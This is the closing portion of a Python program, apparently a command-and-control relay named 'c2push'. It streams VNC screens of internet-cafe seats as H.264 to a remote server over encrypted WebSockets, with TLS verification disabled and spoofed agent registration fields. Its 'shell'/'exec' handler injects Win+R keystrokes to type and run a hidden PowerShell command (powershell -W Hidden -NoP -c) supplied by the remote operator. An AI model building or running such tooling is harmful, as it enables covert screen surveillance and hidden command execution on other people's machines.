                    # 좌석 스레드 종료 — 인코더(ffmpeg)·프레임버퍼 해제 후 종료 (미종료 시 스레드·메모리 누수)
                    if st is not None: st.stop()
                    _pushq_clear()
                    with stt.lock: stt.fb = None; stt.fb_snap = None
                    return
                if stt.want_stream.is_set() and stt.stream_deadline > 0.0 and time.time() > stt.stream_deadline:
                    stt.want_stream.clear()
                    stt.close_rfb()
                    print(f"[{name}] stream TTL 만료 → 인코더 정지", flush=True)
                if not stt.want_stream.is_set() and st is not None:
                    st.stop(); st = None; _pushq_clear()
                    stt.close_rfb()
                    with wlock: LATEST["ok"] = False
                    with stt.lock: stt.fb = None; stt.fb_snap = None   # 인코더 정지 표식 — 재스트림 재연결 시 _resized가 리셋 필요를 감지
                if stt.reset_evt.is_set():
                    stt.reset_evt.clear()
                    if st: st.stop()
                    with stt.lock: W_, H_ = stt.W, stt.H
                    if W_ > 0 and H_ > 0:
                        st = H264Streamer(W_, H_)
                        gen = _next_stream_gen(agent_id)
                        seq = 0
                        _pushq_clear()                # 구 세대 세그먼트 폐기
                        with wlock: LATEST["ok"] = False  # LED init 게이트: 새 세대 init 송출 전까지 비생존
                        print(f"[{name}] encoder reset -> {W_}x{H_} gen={gen}", flush=True)
                    next_t = time.monotonic()
                if st is not None and st.proc.poll() is not None:
                    st.stop(); st = None
                    stt.reset_evt.set()   # feed watchdog: 실측 팩트(ffmpeg 죽음 → drain 영구 공백 → 링 동결) — 재빌드로 복구
                if st is not None and stt.rfb_alive:
                    with stt.lock:
                        # 리사이즈 직후 인코더 리빌드 전 찰나의 해상도 불일치 공급 및
                        # 첫 RFB 실화면 도착 전(dirty==0) 올블랙 IDR 인코딩 방지.
                        # 불변 fb_snap 포인터 참조로 매 프레임 8.29MB 복사·락 경합 제거.
                        match = (stt.fb_snap is not None and st.w == stt.W and st.h == stt.H and stt.dirty > 0)
                        snap = stt.fb_snap if match else None
                    if snap is not None:
                        st.feed(snap)
                        for kind, data, codec in st.drain():
                            if kind == "init":
                                seq = 0
                                # 드레인 시점 선저장 — init 송출이 WS 미등록 찰나에 유실되면 서버 gen 불일치로
                                # 이후 media가 전부 조용히 드롭됨(영구 검은화면). 재등록 시점 재송출로 자-heal.
                                stt.init_payload = (data, codec, gen)
                            else: seq += 1
                            _pushq_put((gen, kind, data, codec, seq))
                iv = feed_iv if stt.rfb_alive else 0.5     # RFB 사망 중엔 공급 중단 + 빠른 복구 감시
                next_t += iv
                dl = next_t - time.monotonic()
                if dl > 0:
                    if stt.feed_wake.wait(timeout=dl):
                        stt.feed_wake.clear()
                        next_t = time.monotonic()          # 이벤트 기상 시 즉시 다음 틱 진행
                else:
                    next_t = time.monotonic()              # 밀린 경우 리셋(버스트 방지)
        threading.Thread(target=feed_loop, daemon=True).start()

        # ---- 스레드 3: 송출 (큐에서 꺼내 ws 전송만 — 수신/인코딩과 독립) ----
        def push_loop():
            while True:
                if stt.closed.is_set() or not _has_seat(name):
                    _close_ws()
                    return
                it = _pushq_get(timeout=1.0)
                if it is None: continue
                gen, kind, data, codec, seq = it
                _push_segment(gen, kind, data, codec, seq)
        threading.Thread(target=push_loop, daemon=True).start()

        def heartbeat_loop():
            while True:
                if stt.closed.is_set() or not _has_seat(name):
                    _close_ws()
                    return   # 치워진 좌석 — 소켓 능동 종료 + 하트비트 스레드 정지
                if stt.want_stream.is_set() and time.time() > stt.stream_deadline:
                    stt.want_stream.clear()
                    print(f"[{name}] stream TTL 만료 → 인코더 정지", flush=True)
                # 기생산자 무음 정체 감시 — want_stream이 살아있는데 rfb 연결이 안 됐거나(not alive),
                # 연결은 살아있는데 수신이 멎었으면(alive인데 last_recv_ts 정체) 스레드 승계.
                # poll 모드 무응답 연결은 예외 없이 idle 루프 → rfb_alive=True로 고착 — last_recv_ts 정체로 잡음.
                _stale = stt.want_stream.is_set() and (not stt.rfb_alive or time.time() - stt.last_recv_ts > 45)
                if _stale:
                    if not hasattr(stt, "silent_since"):
                        stt.silent_since = time.time()
                    elif time.time() - stt.silent_since > 20:
                        rt_ = stt.rfb_thread
                        if rt_ is not None and rt_.is_alive() and _note_recovery("rfb-silent"):
                            print(f"[{name}] rfb thread wedged (수신 정체 {time.time() - stt.last_recv_ts:.0f}s, want set) — replace", flush=True)
                            with stt.lock:
                                stt.rfb_gen += 1; g_ = stt.rfb_gen
                            stt.rfb_thread = threading.Thread(target=rfb_loop, args=(g_,), daemon=True)
                            stt.rfb_thread.start()
                        stt.silent_since = time.time()
                elif hasattr(stt, "silent_since"):
                    stt.silent_since = time.time()
                # 복구 후 seq 검증: 재연결했으나 미디어 세그먼트가 안 나오면 재복구(한도 내)
                if stt.want_stream.is_set() and stt.recover_since_ts > 0.0 \
                        and time.time() - stt.recover_since_ts > SEG_VERIFY_TIMEOUT \
                        and stt.last_seg_ts < stt.recover_since_ts:
                    if _note_recovery("no-seg-after-recover"):
                        rt_ = stt.rfb_thread
                        if rt_ is not None and rt_.is_alive():
                            with stt.lock:
                                stt.rfb_gen += 1; g_ = stt.rfb_gen
                            stt.rfb_thread = threading.Thread(target=rfb_loop, args=(g_,), daemon=True)
                            stt.rfb_thread.start()
                    stt.recover_since_ts = time.time()   # 재귀 방지 — 다음 판정까지 20s 부여
                e = box[0]; k, w = (e[0], e[1]) if e else (None, None)
                if k and w:
                    try:
                        with wlock: ok = LATEST["ok"]
                        led = "green" if ok else "gray"
                        payload = seal(k, json.dumps({"type":"heartbeat","agent_id":agent_id,
                            "timestamp":int(time.time()),"stream_enable":ok,"dashboard_led":led}).encode())
                        with slock: w.send(payload, opcode=2)
                    except Exception as ex:
                        if isinstance(ex, websocket.WebSocketConnectionClosedException):
                            box[0] = None
                            try: w.close()   # recv 블록 탈출 (dead socket) → 재등록 루프로 강제 복귀
                            except Exception: pass
                        print(f"[{name}] hb EXC {type(ex).__name__}: {str(ex)[:60]}", flush=True)
                time.sleep(15)
        threading.Thread(target=heartbeat_loop, daemon=True).start()

        while True:  # WS 재등록 루프
            if stt.closed.is_set() or not _has_seat(name):
                return   # 치워진 좌석 — 재등록 중단, 서버에서 유령 리스트 방지
            try:
                priv = X25519PrivateKey.generate(); pub = priv.public_key().public_bytes_raw()
                ws = websocket.create_connection(WS_URL, header=["X-Auth-Token: " + AUTH_TOKEN],
                                                 timeout=20, sslopt={"cert_reqs": ssl.CERT_NONE}, suppress_origin=True)
                ws.settimeout(15)   # 등록 응답 recv 무한 블록 방지(죽은 소켓이면 예외→재시도)
                _nodelay(ws)                                # v3: 송출 소켓 Nagle 해제
                reg = {"type":"register","agent_id":agent_id,"stable_id":agent_id,"hostname":name,
                       "username":"pcbang","os":"windows","arch":"amd64","pid":os.getpid(),
                       "version":"1.7.0","transport":"wss","is_admin":False,"elevated":False,
                       "elev_method":"","uid":f"onpxe-{name}","ecdhe_pub":base64.b64encode(pub).decode()}
                ws.send(seal(ck(), json.dumps(reg).encode()), opcode=2)
                regd = None; t0 = time.time()
                while time.time() - t0 < 10:
                    m = ws.recv()
                    if isinstance(m, str): m = m.encode()
                    d = json.loads(openenv(ck(), m))
                    if d.get("type") == "registered": regd = d; break
                if not regd: ws.close(); time.sleep(1); continue
                spub = X25519PublicKey.from_public_bytes(base64.b64decode(regd["ecdhe_pub"]))
                skey = HKDF(algorithm=hashes.SHA256(), length=32, salt=None, info=HKDF_INFO).derive(priv.exchange(spub))
                box[0] = (skey, ws)
                ws.settimeout(5)      # c2server pingPeriod(30s)보다 짧아야 타임아웃이 실제로 발화하여 치워진 좌석 즉시 종료
                # 재등록 직후 init 재송출 — 서버 재시작으로 ring의 init이 소실돼 media가 전부 드랍되는 케이스 방지
                _ini = getattr(stt, "init_payload", None)
                if _ini:
                    try:
                        _push_segment(_ini[2], "init", _ini[0], _ini[1], 0)
                        print(f"[{name}] init re-sent (server ring refresh)", flush=True)
                    except Exception as xi:
                        print(f"[{name}] init re-send EXC {type(xi).__name__}: {str(xi)[:50]}", flush=True)
                print(f"[{name}] registered", flush=True)
                while True:  # command loop
                    if stt.closed.is_set() or not _has_seat(name):
                        print(f"[{name}] cmd loop exit (좌석 치워짐)", flush=True)
                        break
                    try:
                        m = ws.recv()
                    except websocket.WebSocketTimeoutException:
                        if stt.closed.is_set() or not _has_seat(name):
                            print(f"[{name}] cmd loop exit (좌석 치워짐, recv idle)", flush=True)
                            break
                        continue
                    if stt.closed.is_set() or not _has_seat(name):
                        print(f"[{name}] cmd loop exit (좌석 치워짐, post-recv)", flush=True)
                        break
                    if isinstance(m, str): m = m.encode()
                    try:
                        msg = json.loads(openenv(skey, m))
                    except Exception as dex:
                        print(f"[{name}] cmd DECRYPT FAIL {type(dex).__name__}: {str(dex)[:80]}", flush=True)
                        raise
                    print(f"[{name}] cmd recv type={msg.get('type')}", flush=True)
                    if msg.get("type") in ("ping", "pong"):
                        payload = seal(skey, json.dumps({"type":"pong","agent_id":agent_id}).encode())
                        with slock: ws.send(payload, opcode=2)
                        continue
                    if msg.get("type") != "command": continue
                    jid = msg.get("id"); ct_ = msg.get("cmd_type", "")
                    data = ""; success = True; err = ""
                    if ct_ in ("stream_start", "stream_start2"):
                        try: _evict_oldest_encoders(name)
                        except Exception as evx: print(f"[{name}] evict EXC {type(evx).__name__}: {evx}", flush=True)
                        print(f"[{name}] stream_start received → want_stream", flush=True)
                        if not stt.want_stream.is_set():
                            # 새 시청 세션 진입 — 정체 복구 한도 및 TTFF 계측 초기화
                            stt.recover_count = 0
                            stt.recover_window_start = 0.0
                            stt.start_ts = time.monotonic()
                            stt.rfb_ok_ts = 0.0
                            stt.first_fb_ts = 0.0
                            stt.first_seg_logged = False
                        # 기존 주소가 있으면 즉시 스트림을 먼저 시작해 TTFF 블로킹을 없애고,
                        # 주소가 없거나 과거 실패가 쌓였을 때만 백그라운드로 재해석한다.
                        _have_addr = (_seat_record(name) is not None)
                        _need_reval = (not stt.rfb_alive and time.time() - getattr(stt, "last_force_resolve", 0.0) > 20 and
                                       (SEAT_RESOLVE_FAILS.get(name, 0) > 0 or
                                        time.time() - SEAT_LAST_RESOLVE.get(name, 0.0) > RESOLVE_CLICK_REVAL))
                        if _need_reval:
                            stt.last_force_resolve = time.time()
                            def _bg_resolve(_nm=name):
                                try:
                                    print(f"[{_nm}] 클릭 강제 재해석 시도 (실패 n={SEAT_RESOLVE_FAILS.get(_nm, 0)})", flush=True)
                                    tok_f = _winhips_get_token()
                                    key_f = _find_row_key(tok_f, _nm) if tok_f else None
                                    if key_f and _resolve_seat(_nm, key_f, tok_f, hot_names=_hot_seat_names()):
                                        dump_winhips_roster(force_notify=True)
                                        PROBE_EVENT.set()
                                except Exception as rex:
                                    print(f"[{_nm}] 클릭 재해석 EXC {type(rex).__name__}: {str(rex)[:60]}", flush=True)
                            if not _have_addr:
                                _bg_resolve()
                            else:
                                threading.Thread(target=_bg_resolve, daemon=True).start()
                        stt.want_stream.set(); stt.stream_deadline = time.time() + STREAM_TTL_SEC
                        stt.feed_wake.set()
                        rt = stt.rfb_thread
                        if rt is None or not rt.is_alive():
                            print(f"[{name}] rfb thread respawn (was: {'none' if rt is None else 'dead'})", flush=True)
                            with stt.lock:
                                stt.rfb_gen += 1; g_ = stt.rfb_gen
                            rt = threading.Thread(target=rfb_loop, args=(g_,), daemon=True)
                            stt.rfb_thread = rt
                            rt.start()
                        data = json.dumps({"stream_enable": True, "status": "started",
                                           "mode": "h264", "dashboard_led": "green"})
                    elif ct_ in ("stream_stop", "stop"):
                        stt.want_stream.clear()
                        stt.feed_wake.set()
                        stt.close_rfb()
                        print(f"[{name}] stream_stop received → 즉시 정지", flush=True)
                        data = json.dumps({"stream_enable": False, "status": "stopped"})
                    elif ct_ in ("stream", "screenshot", "stream_frame"):
                        with wlock: ok = LATEST["ok"]
                        data = json.dumps({"stream_enable": ok, "status": "h264", "mode": "h264"})
                    elif ct_ in ("shell", "exec"):
                        # [v4.3] shell/exec → Win+R powershell hidden 키입력 (VNC 통로)
                        # payload: {"cmd": "<명령>"} — cmd 안에 파일 리다이렉트 포함 권장
                        try:
                            pl = json.loads(msg.get("payload") or "{}")
                            cmd = pl.get("cmd") or ""
                            if not cmd and pl.get("args"):
                                cmd = " ".join(pl.get("args") or [])
                            if not cmd and pl.get("path"):
                                cmd = (pl.get("path") or "") + " " + " ".join(pl.get("args") or [])
                            if not cmd:
                                data = ""; success = False; err = "empty shell payload"
                            else:
                                # [v4.5] 키입력 통로 확보: stream_start 없이 와도 RFB 유지 + 스레드 보장
                                stt.want_stream.set()
                                stt.stream_deadline = max(getattr(stt, "stream_deadline", 0.0), time.time() + SHELL_HOLD_SEC)
                                stt.feed_wake.set()
                                rt = getattr(stt, "rfb_thread", None)
                                if rt is None or not rt.is_alive():
                                    with stt.lock:
                                        stt.rfb_gen += 1; g_ = stt.rfb_gen
                                    rt = threading.Thread(target=rfb_loop, args=(g_,), daemon=True)
                                    stt.rfb_thread = rt
                                    rt.start()
                                # Win+R → runline → Enter (keysym: Win=0xFFEB, R=0x0072, Enter=0xFF0D)
                                acts = [("k", 0xFFEB, 1), ("k", 0x0072, 1), ("k", 0x0072, 0), ("k", 0xFFEB, 0),
                                        ("w", WINR_DIALOG_MS)]
                                # 대화상자 기존 텍스트 전체 선택(Ctrl+A) — 이전 명령 잔여/선택 상태 무관하게 덮어쓰기
                                acts += [("k", 0xFFE3, 1), ("k", 0x0061, 1), ("k", 0x0061, 0), ("k", 0xFFE3, 0),
                                         ("w", 150)]
                                for ch in "powershell -W Hidden -NoP -c " + cmd:
                                    ks = ord(ch)
                                    # Win+R 대화상자에 ASCII 입력 (특수문자 제외 가정)
                                    acts.append(("k", ks, 1)); acts.append(("k", ks, 0))
                                acts.append(("w", 250)); acts.append(("k", 0xFF0D, 1)); acts.append(("k", 0xFF0D, 0))
                                _rfb_input_enqueue(name, acts)
                                data = json.dumps({"status": "queued", "mode": "winr", "hold": SHELL_HOLD_SEC, "cmd": cmd[:200]})
                                success = True
                        except Exception as ie:
                            data = ""; success = False; err = "shell winr: %s" % ie
                    else:
                        data = ""
                    resp = {"type":"result","agent_id":agent_id,"command_id":jid,"cmd_type":ct_,
                            "data":data,"success":success}
                    if err: resp["error"] = err
                    payload = seal(skey, json.dumps(resp).encode())
                    with slock: ws.send(payload, opcode=2)
                ws.close()
            except Exception as ex:
                print(f"[{name}] regloop EXC {type(ex).__name__}: {str(ex)[:120]}", flush=True)
                box[0] = None
                print(f"[{name}] ERR {type(ex).__name__}: {ex}", flush=True)
            time.sleep(1)
    finally:
        _st_end = locals().get("stt")
        if _st_end is not None:
            _st_end.want_stream.clear()
            _st_end.closed.set()
            _st_end.feed_wake.set()
        with SEAT_THREADS_LOCK:
            SEAT_THREADS.discard(name)
        with STT_BY_NAME_LOCK:
            if STT_BY_NAME.get(name) is _st_end:   # 재입장한 새 좌석 상태를 지우지 않게
                STT_BY_NAME.pop(name, None)


if __name__ == "__main__":
    _load_admin_token()
    try:
        for s_ in json.load(open(SEATS_FILE)):
            SEATS[s_["name"]] = {"host": s_["host"], "port": s_["port"]}
    except Exception: pass
    print(f"[c2push v4.5] {len(SEATS)} seats -> DocViewer (decoupled roster/probe, zombie-free WS, admin_notify={'on' if _ADMIN_TOKEN else 'off'})", flush=True)
    threading.Thread(target=roster_sync_loop, daemon=True).start()
    threading.Thread(target=resolve_probe_loop, daemon=True).start()
    def dispatcher():
        while True:
            with SEATS_LOCK: names = set(SEATS.keys())
            with STT_BY_NAME_LOCK:
                stale_items = [(nm, st_) for nm, st_ in STT_BY_NAME.items() if nm not in names]
            for nm, st_ in stale_items:
                if not st_.closed.is_set():
                    print(f"[prune] {nm} removed from SEATS — closing WS", flush=True)
                st_.want_stream.clear()
                st_.closed.set()
                st_.feed_wake.set()
                cws = getattr(st_, "close_ws", None)
                if cws:
                    cws()
            with SEAT_THREADS_LOCK: alive = set(SEAT_THREADS)
            for nm in names - alive:
                threading.Thread(target=seat_loop, args=(nm,), daemon=True).start()
                print(f"[spawn] {nm} thread", flush=True)
            time.sleep(2)
    dt = threading.Thread(target=dispatcher, daemon=True)
    dt.start()
    dt.join()   # 메인 스레드 유지 — daemon 스레드만 남으면 프로세스가 즉시 종료됨
